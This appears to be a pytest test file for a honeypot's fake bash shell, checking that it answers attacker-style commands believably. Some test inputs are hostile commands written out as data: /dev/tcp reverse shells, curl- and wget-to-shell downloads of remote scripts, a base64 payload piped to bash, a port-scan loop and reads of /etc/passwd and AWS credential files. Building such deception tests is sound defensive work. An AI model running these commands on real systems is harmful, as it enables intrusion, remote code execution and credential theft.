# NovaShield - Copyright (C) 2026 GamerNova.net and Crypto90
# SPDX-License-Identifier: AGPL-3.0-or-later
"""What the fake shell answers to the commands bots and agents really send: patterns, redirections, loops, small tools."""
import fnmatch
import pickle
import random
import re

import pytest

from novashield import honeymatch, honeyshell, honeysys, honeyworld, traps
from novashield.settings_store import DEFAULTS

ANSWERS = {
    "cat /proc/cpuinfo | grep name | wc -l": "{cores}", "grep -c ^processor /proc/cpuinfo": "{cores}", "egrep -c 'model name|nothing' /proc/cpuinfo": "{cores}",
    "free -m | grep Mem | awk '{{print $2 ,$3, $4, $5, $6, $7}}' | wc -w": "6", "cat /etc/passwd | cut -d: -f1,7 | head -2": "root:/bin/bash\ndaemon:/usr/sbin/nologin",
    "grep -E '^(root|ubuntu):' /etc/passwd | cut -d: -f1": "root\nubuntu", "grep 'root\\|daemon' /etc/passwd | wc -l": "2", "grep -iE 'ROOT|ubuntu' /etc/passwd | wc -l": "2", "grep -F 'x:0' /etc/passwd | wc -l": "1",
    "echo a1b22c | grep -oE '[0-9]+'": "1\n22", "ip a | grep -oP '(?<=inet )[\\d.]+' | tail -1": "{ip}", "ip a | grep -oE 'inet ([0-9]{{1,3}}\\.){{3}}[0-9]{{1,3}}' | tail -1": "inet {ip}",
    "echo Hello | grep -o l | wc -l": "2", "grep -v '^#' /etc/hosts | grep -v '^$' | head -1": "127.0.0.1 localhost",
    "awk -F: '{{print $1}}' /etc/passwd | head -2": "root\ndaemon", "awk -F: '/^root/{{print $1, $NF}}' /etc/passwd": "root /bin/bash", "awk 'NR==2 {{print $2;}}' /etc/hosts": "{host}",
    "cat /etc/os-release | awk -F= '/^ID=/{{print $2}}'": "ubuntu", "echo a b c | awk '{{print $3, NR}}'": "c 1",
    "echo aaa | sed 's/a/b/'": "baa", "echo aaa | sed 's/a/b/g'": "bbb", "echo a/b | sed 's#/#-#'": "a-b", "echo 'one two' | sed -E 's/(\\w+) (\\w+)/\\2 [&]/'": "two [one two]", "echo x=1 | sed 's/=.*//'": "x",
    "echo 'a  b' | sed 's/ \\+/ /g'": "a b", "sed -n 2p /etc/passwd | cut -d: -f1": "daemon", "sed -n '1,2p' /etc/passwd | wc -l": "2", "sed '1d' /etc/hosts | head -1": "127.0.1.1 {host}", "echo abc | sed 's/x*/-/g'": "-a-b-c-",
    "printf 'x\\n' > /tmp/s; sed -i 's/x/y/' /tmp/s; cat /tmp/s": "y",
    "ls /nope > /dev/null 2>&1; echo $?": "2", "ls /nope 2>/dev/null || echo missing": "missing", "ls /nope &> /tmp/e; wc -l < /tmp/e": "1", "echo a > /tmp/r 2>&1; echo b >> /tmp/r; cat /tmp/r": "a\nb", "echo err >&2 | wc -l": "err\n0",
    "for i in a b; do for j in 1 2; do echo $i$j; done; done": "a1\na2\nb1\nb2", "for x in 1; do false; done && echo ok || echo no": "no", "if [ -f /nope ]; then echo 1; elif true; then echo 2; else echo 3; fi": "2",
    "i=0; while [ $i -lt 3 ]; do echo $i; i=$((i+1)); done | tail -1": "2", "until true; do echo no; done; echo end": "end", "head -2 /etc/passwd | while IFS= read -r line; do echo \"<$line>\"; done | cut -c1-5": "<root\n<daem",
    "while read a b; do echo $b; done < /etc/hosts | head -1": "localhost", "{{ echo a; echo b; }} | wc -l": "2", "echo \"$(echo \"a b\")\" 'c'": "a b c", "echo a\necho b": "a\nb",
    "cat <<EOF > /tmp/h\none $HOME\ntwo\nEOF\ncat /tmp/h": "one /root\ntwo", "cat <<'EOF'\n$HOME\nEOF": "$HOME", "echo aWQgLXU= | base64 -d | bash": "0", "printf '%s=%03d\\n' a 7 b 8": "a=007\nb=008",
    "find /etc -name 'host*' | sort": "/etc/hostname\n/etc/hosts", "find /etc -name 'HOST*'": "", "find /etc -iname 'HOSTN*'": "/etc/hostname", "pgrep -f 'sshd: root' | wc -l": "1", "echo a | tr a-z A-Z": "A", "echo hello | tr -d a-l": "o", "env env sudo whoami": "root",
    "up() {{ wget -q http://192.0.2.9/a; }}; uname -s; id -u": "Linux\n0", "f() {{ echo func; }}; f": "func", "function g {{ echo g2; }}; g | tr g h": "h2", "f(){{ echo $2 $1 $#; }};f a b\nf c": "b a 2\nc 1",
    "get () {{ if [ -x /nope ]; then return; fi; return 3; }}; get || echo $?": "3", "function h()\n{{\n  echo h\n}} 2>/dev/null\nfor i in 1 2; do h; done": "h\nh", "f() {{ for x in \"$@\"; do echo \"<$x>\"; done; }}; f 'a b' c": "<a b>\n<c>",
    "f() {{ echo a; exit 4; }}; (f; echo b); echo $?": "a\n4", "f() {{ while [ $# -gt 0 ]; do echo $1; shift; done; }}; f x y": "x\ny", "f() {{ cd /tmp; X=5; }}; (f; pwd); pwd; f; pwd; echo $X": "/tmp\n/root\n/tmp\n5",
    "(while true; do echo a; break; done) & echo k": "a\nk", "( for i in 1 2; do echo $i; done ) | wc -l": "2", "(cd /tmp && pwd); pwd": "/tmp\n/root", "(if true; then echo a; fi) 2>&1": "a", "if (false); then echo a; else echo b; fi": "b",
    "case $(uname -m) in x86_64|amd64) A=x;; aarch64) A=y;; esac; echo $A": "x", "case ab in\n(a) echo 1 ;;\na*) if true; then echo 2; fi ;;\n*) echo 3\nesac": "2", "for f in a b; do case $f in b) echo B;; esac; done; echo z": "B\nz",
    "for ((i=0;i<3;i++)); do echo $i; done | tail -1": "2", "i=1; ((i+=2)); echo $i $((i++)) $(($i*2))": "3 3 8", "! true; echo $?": "1", "if ! which nope; then echo m; fi": "m", "time for i in 1; do echo a; done": "a",
    "for i in 1 2 3; do [ $i = 2 ] && continue; echo $i; done": "1\n3", "while :; do echo a; break; done": "a", "echo a &>> /tmp/x; echo b >| /tmp/y; cat /tmp/x /tmp/y": "a\nb", "while read x; do echo \"-$x\"; done < <(echo a; echo b)": "-a\n-b",
    "bash <(curl -s http://192.0.2.9/x); echo z": "z", "echo a (b) c)": "a (b) c)", "a=(1 2); echo z": "z", "exec 3<>/dev/null; echo z >&2 | cat <&3": "z", "echo done; echo esac": "done\nesac",
    "echo x >&5; echo $?; ls": "-bash: 5: Bad file descriptor\n1", "{{ echo a; echo b >&2; }} 3>&1 1>&2 2>&3 | tr a-z A-Z": "a\nB", "exec 3>&1; echo a >&3; echo b >&3 | cat": "a\nb", "echo 5 2>&1; echo 12>/tmp/n; cat /tmp/n": "5",
    "cat < /nope < /none": "-bash: /nope: No such file or directory",
}
CONNECT = {  # bash itself opens /dev/tcp/HOST/PORT
    "bash -i >& /dev/tcp/192.0.2.3/4444 0>&1": "{bash}connect: Connection timed out\n{bash}/dev/tcp/192.0.2.3/4444: Connection timed out", "sh -i >& /dev/udp/192.0.2.3/4444 0>&1": "",
    "touch /tmp/a; rm /tmp/a > /dev/tcp/127.0.0.1/9; ls /tmp/a": "{bash}connect: Connection refused\n{bash}/dev/tcp/127.0.0.1/9: Connection refused\n/tmp/a",
    "exec 196<>/dev/tcp/192.0.2.3/80; sh <&196 >&196 2>&196": "{bash}connect: Connection timed out\n{bash}/dev/tcp/192.0.2.3/80: Connection timed out\n{bash}196: Bad file descriptor",
    "cat < /dev/tcp/files.example/80": "{bash}files.example: Temporary failure in name resolution\n{bash}/dev/tcp/files.example/80: Invalid argument",
    "for p in 22 9; do (echo > /dev/tcp/127.0.0.1/$p) 2>/dev/null && echo $p open; done": "22 open", "echo a > /dev/tcp/192.0.2.3/80 2>/dev/null; echo $?": "{bash}connect: Connection timed out\n{bash}/dev/tcp/192.0.2.3/80: Connection timed out\n1",
    "echo a 2>/dev/null > /dev/tcp/192.0.2.3/80; echo $?": "1", "T=/dev/tcp/192.0.2.3/80; echo a > $T || echo b": "{bash}connect: Connection timed out\n{bash}/dev/tcp/192.0.2.3/80: Connection timed out\nb",
}


def system():
    return honeysys.System(honeysys.identity("answers"), honeysys.Overlay(), peer="198.51.100.20")


@pytest.mark.parametrize("line", ANSWERS)
def test_common_commands(line):
    s = system()
    want = ANSWERS[line].format(cores=s.ident.cores, ip=s.ident.ip, host=s.hostname)
    assert s.run(line.replace("{{", "{").replace("}}", "}")) == want


@pytest.mark.parametrize("line", CONNECT)
def test_connections_bash_opens_itself(line):
    for terminal, name in ((True, "-bash: "), (False, "bash: line 1: ")):
        s = honeysys.System(honeysys.identity("answers"), honeysys.Overlay(), terminal=terminal)
        assert s.run(line) == CONNECT[line].format(bash=name) and (s.delay >= 2) == ("/tcp/192.0.2.3" in line)


def test_fake_downloads_answer_like_wget_and_curl():
    """What they tell goes to the screen, not into a pipe, and nothing is left where no file was asked for."""
    bait = traps.Bait(1, "honeypot", None, "", "abcdefg", "ops_abcdefg", "pw123", "seed")
    sh = honeyshell.Shell(bait, honeyshell.Visitor(0), DEFAULTS, "srv", opts=honeyworld.Options(questions=False, downloads=True))
    before = sh.run("ls -a")[0]
    for line in ("wget -qO- http://192.0.2.3/x.sh | sh", "wget -q -O - http://192.0.2.10/x | sh", "curl -fsSL http://192.0.2.3/x.sh | sh", "bash -c \"$(curl -fsSL http://192.0.2.3/x.sh)\"",
                 "curl -s http://192.0.2.3/x.sh | bash -s -- -y", "curl -so /dev/null http://192.0.2.3/x.sh; cat /dev/null"):
        assert sh.run(line)[0] == "" and sh.status == 0, line
    said = sh.run("wget -O - http://192.0.2.3:8080/x.sh | sh")[0]
    assert "Connecting to 192.0.2.3:8080... connected." in said and "Resolving" not in said and "Saving to: ‘STDOUT’" in said and "written to stdout" in said and "not found" not in said
    said = sh.run("curl http://192.0.2.3/x.sh | sh")[0]
    assert said.startswith("  % Total") and "not found" not in said and sh.run("ls -a")[0] == before
    said = sh.run("cd /tmp; wget https://files.example/a.sh 2>&1 | grep -c :443; curl -sLO http://192.0.2.3/b.sh; curl -o c.sh http://192.0.2.3/c 2>/dev/null; wget -q http://192.0.2.3/d.sh -O e.sh; ls *.sh")[0]
    assert said == "1\na.sh\nb.sh\nc.sh\ne.sh"
    assert sh.run("chmod +x b.sh; ./b.sh")[0] == "-bash: ./b.sh: cannot execute binary file: Exec format error"


def test_what_came_before_exit_is_shown():
    assert system().execute("uname -s; exit; uname -r") == ("Linux", True)
    s = system()
    assert s.execute("exit 3")[1] and s.status == 3 and not s.execute("echo $(exit)")[1]


def test_a_function_stays_for_the_session():
    s = system()
    assert s.run("get() { echo \"$1 to $2\"; }") == "" and s.run("get a b") == "a to b"
    s.run("unset -f get")
    assert s.run("get a b") == "-bash: get: command not found"
    s.run("; ".join(f"f{n}() {{ echo {'x' * 200}; }}" for n in range(15)))
    for n in range(20):
        s.run("; ".join(f"g{n}_{k}() {{ echo {'x' * 200}; }}" for k in range(15)))
    assert s.run("f3") == "x" * 200 and s.run("g19_3") == "-bash: g19_3: command not found" and len(pickle.dumps(s)) < 200_000  # only so much is kept


def test_bait_files_hold_the_configured_key_as_it_is():
    bait = traps.Bait(1, "honeypot", None, "", "abcdefg", "ops_abcdefg", "pw123", "seed")
    kid, secret = "AKIAIOSFODNN7EXAMPLE", "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    sh = honeyshell.Shell(bait, honeyshell.Visitor(0), {**DEFAULTS, "traps_aws_key_id": kid, "traps_aws_secret": secret}, "srv")
    assert sh.run("cat /root/.aws/credentials")[0] == f"[default]\naws_access_key_id = {kid}\naws_secret_access_key = {secret}"
    made = honeyshell.Shell(bait, honeyshell.Visitor(0), DEFAULTS, "srv").run("cat ~/.aws/credentials")[0]
    assert re.search(r"^aws_access_key_id = AKIA[A-Z2-7]{16}$", made, re.M)


# --------------------------------------------------------------------------- the matcher against Python's own


def _made_up(r: random.Random, depth: int = 0) -> str:
    out = ""
    for _ in range(r.randint(1, 4)):
        k = r.random()
        if k < 0.25 and depth < 2:
            out += "(" + _made_up(r, depth + 1) + (("|" + _made_up(r, depth + 1)) if r.random() < 0.4 else "") + ")"
        else:
            out += r.choice(("a", "b", "c", ".", "[ab]", "[^a]", "[a-c]", r"\w", r"\d", r"\s", "1", " ", r"\.", "x", r"\b"))
            if not out.endswith(r"\b") and r.random() < 0.35:
                out += r.choice(("*", "+", "?", "{1,2}", "{2}", "*?", "+?"))
    return ("^" if depth == 0 and r.random() < 0.15 else "") + out + ("$" if depth == 0 and r.random() < 0.15 else "")


def test_patterns_find_what_the_re_module_finds():
    r = random.Random(62)
    for _ in range(4000):
        p, text = _made_up(r), "".join(r.choice("aabbc1 x.") for _ in range(r.randint(0, 14)))
        want, got = re.search(p, text), honeymatch.Pattern(p).search(text)
        assert (got and got[:2]) == (want and [want.start(), want.end()]), (p, text)


def test_file_names_match_like_fnmatch():
    r = random.Random(62)
    for _ in range(20000):
        p = "".join(r.choice(("*", "?", "a", "b", ".", "[ab]", "[!a]", "[", "]")) for _ in range(r.randint(0, 7)))
        name = "".join(r.choice("ab.[") for _ in range(r.randint(0, 8)))
        assert honeymatch.glob(p, name) == fnmatch.fnmatchcase(name, p), (p, name)


@pytest.mark.parametrize("pattern,basic,text,want", [
    ("a\\{2\\}b\\?", True, "xaab", "aab"), ("\\(ab\\)*c", True, "ababc", "ababc"), ("a+b", True, "aab a+b", "a+b"), ("^\\*", True, "*x", "*"), ("a|b", True, "xa|b", "a|b"), ("[[:digit:]]\\+", True, "ab12", "12"),
    ("[[:space:]]x", False, "a x", " x"), ("\\<b\\w+", False, "ab bcd", "bcd"), ("inet \\K[0-9.]+", False, "inet 192.0.2.7/24", "192.0.2.7"), ("\\w+(?=/24)", False, "192.0.2.7/24", "7"), ("(?:ab)+", False, "xabab", "abab"),
    ("[]a]+", False, "x]a]", "]a]"), ("x{", False, "x{", "x{")])
def test_pattern_syntax(pattern, basic, text, want):
    m = honeymatch.Pattern(pattern, extended=not basic).search(text)
    assert m and text[m[0]:m[1]] == want
